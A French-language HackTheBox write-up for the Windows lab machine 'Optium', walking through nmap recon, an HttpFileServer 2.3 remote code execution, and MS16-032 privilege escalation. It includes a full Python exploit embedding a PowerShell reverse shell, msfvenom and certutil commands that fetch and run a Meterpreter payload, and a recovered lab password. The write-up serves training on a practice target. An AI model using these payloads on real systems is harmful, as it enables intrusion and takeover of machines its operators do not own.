---
description: >-
  Optium HackTheBox Easy Windows machine writeup covering HttpFileServer 2.3 exploitation [RCE], System Recognition - Windows Exploit Suggester, and Windows Server 12 (MS16-032) [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Optium HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/6" %}

{% hint style="warning" %}
**Skills:**

* HttpFileServer 2.3 Exploitation \[RCE]
* System Recognition - Windows Exploit Suggester
* Windows Server 12 (MS16-032) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2469).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2470).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap --open -p- -sS --min-rate 5000 -vvv -n -Pn 10.10.10.8 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{2A4D02E9-3F5C-40F4-AA42-05F0A0DD3E29}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80)

<figure><img src="../../../.gitbook/assets/image (2471).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80 10.10.10.8 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2472).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/{E147D6CF-06B9-40E8-8BF6-7B51ADAB6152}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Exploitation**

### **Port 80 : HttpFileServer 2.3**

Un serveur web HttpFileServer 2.3 a été découvert. Après recherche, cette version est vulnérable à une exécution de code à distance (RCE).

<figure><img src="../../../.gitbook/assets/{731A3DDC-DEAA-4E3E-AA5C-B44C842E17CD}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2473).png" alt="" width="503"><figcaption></figcaption></figure>

### **Recherche de l'Exploit**

Commande :

```bash
searchsploit -m windows/remote/49584.py
```

{% embed url="https://www.exploit-db.com/exploits/39161" %}

**Script Python Personnalisé**

<figure><img src="../../../.gitbook/assets/image (2474).png" alt=""><figcaption></figcaption></figure>

**Script Python Personnalisé**

Le script doit être modifié pour inclure les paramètres suivants :

* `LHOST` : votre IP locale (VPN).
* `LPORT` : port local d'écoute (ex. 4444).
* `RHOST` : IP de la cible.
* `RPORT` : port du service vulnérable (ex. 80).

```python
import base64
import os
import urllib.request
import urllib.parse

lhost = "10.10.14.12"
lport = 4444
rhost = "10.10.10.8"
rport = 80

# Define the command to be written to a file
command = f'$client = New-Object System.Net.Sockets.TCPClient("{lhost}",{lport}); $stream = $client.GetStream(); [byte[]]$bytes = 0..65535|%{{0}}; while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){{; $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i); $sendback = (Invoke-Expression $data 2>&1 | Out-String ); $sendback2 = $sendback + "PS " + (Get-Location).Path + "> "; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush()}}; $client.Close()'

# Encode the command in base64 format
encoded_command = base64.b64encode(command.encode("utf-16le")).decode()
print("\nEncoded the command in base64 format...")

# Define the payload to be included in the URL
payload = f'exec|powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -WindowStyle Hidden -EncodedCommand {encoded_command}'

# Encode the payload and send a HTTP GET request
encoded_payload = urllib.parse.quote_plus(payload)
url = f'http://{rhost}:{rport}/?search=%00{{.{encoded_payload}.}}'
urllib.request.urlopen(url)
print("\nEncoded the payload and sent a HTTP GET request to the target...")

# Print some information
print("\nPrinting some information for debugging...")
print("lhost: ", lhost)
print("lport: ", lport)
print("rhost: ", rhost)
print("rport: ", rport)
print("payload: ", payload)

# Listen for connections
print("\nListening for connection...")
os.system(f'nc -nlvp {lport}')
```

Mettez votre machine en écoute :

```bash
rlwrap nc -nlvp 4444
```

<figure><img src="../../../.gitbook/assets/{7D74FA44-9B58-4A85-B29F-DB73C112364F}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{57879AB5-FF32-420A-86D7-FD92EE985043}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### **Reconnaissance winPEAS** <a href="#reconnaissance-avec-win-peacex64.exe" id="reconnaissance-avec-win-peacex64.exe"></a>

Nous avons lancé l'outil winPEAS pour effectuer une reconnaissance sur la machine cible via winrm. L'objectif est de découvrir des informations sensibles et d'identifier des vulnérabilités potentielles.

{% embed url="https://github.com/carlospolop/PEASS-ng/releases/tag/20220717" %}

**Téléchargement et exécution de l'outil winPEAS**

```
Invoke-WebRequest -Uri "http://10.10.14.12/winPEASx64.exe" -OutFile "winPEAS.exe"
.\winPEAS.exe
```

<figure><img src="../../../.gitbook/assets/{B96B1BEF-3D88-4DE0-8DF3-1D78B38CB2FD}.png" alt=""><figcaption></figcaption></figure>

Cela a permis de découvrir des informations critiques, telles que des mots de passe et des détails sur la version du système d'exploitation.

<figure><img src="../../../.gitbook/assets/{14CF745C-F1A6-42BF-AE0E-A392FC2358A1}.png" alt=""><figcaption></figcaption></figure>

**Découverte de Mots de Passe**

`kostas:kdeEjDowkS*`

En outre, l'outil a révélé que la machine exécutait Windows Server 2012 R2 Standard, une version vulnérable avec un exploit associé pour l'escalade de privilèges via le noyau.

<figure><img src="../../../.gitbook/assets/{658C8C8D-AFCC-4458-A750-A49B85BEF8C8}.png" alt=""><figcaption></figcaption></figure>

### Kernel Explotation:

Nous avons recherché des exploits spécifiques à Windows Server 2012 R2 pour l'escalade locale des privilèges. L'exploit **MS16-032** s'est avéré être pertinent pour cette version de Windows.

{% embed url="https://github.com/SecWiki/windows-kernel-exploits" %}

* **MS16-032** pour Windows 2012 R2 (local privilege escalation).

{% embed url="https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS16-032" %}

### **Reverse Shell via Metasploit**

Nous avons ensuite créé un fichier .exe pour établir une reverse shell depuis Metasploit. Les étapes suivantes ont été suivies :

Mise en écoute sur Metasploit :

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.14.12
set LPORT 4444
exploit -j
```

Création du payload `shell.exe` avec la commande suivante :

<pre class="language-bash"><code class="lang-bash"><strong>msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.12 LPORT=4444 -f exe -o shell.exe
</strong></code></pre>

Transfert du payload à l'aide d'un serveur HTTP Python et de `certutil` :

```bash
python3 -m http.server
```

```powershell
certutil.exe -f -urlcache -split http://10.10.14.12:8000/shell.exe
```

Une fois le fichier transféré, nous avons réussi à établir une session Meterpreter (session 1).

<figure><img src="../../../.gitbook/assets/{E5EC4AAC-05B1-49B0-A905-6BE38E958335}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation Vulnerability MS16-032**

Après avoir obtenu l'accès à la machine, nous avons recherché l'exploit vulnérable dans Metasploit :

`exploit/windows/local/ms16_032_secondary_logon_handle_privesc`

<figure><img src="../../../.gitbook/assets/{C17F2E45-D535-442F-8595-F9E1656ECA02}.png" alt="" width="563"><figcaption></figcaption></figure>

Nous avons configuré les sessions, défini `LHOST` et `LPORT`, et choisi la cible Windows x64 pour éviter tout conflit. Après l'exécution de l'exploit, nous avons obtenu un accès complet au système cible.

<figure><img src="../../../.gitbook/assets/{B41B6ED5-23DE-4E9C-8FB5-914445EE515F}.png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2475).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{99D019C2-02A3-4AC1-8036-8BE015B4814F}.png" alt="" width="523"><figcaption></figcaption></figure>
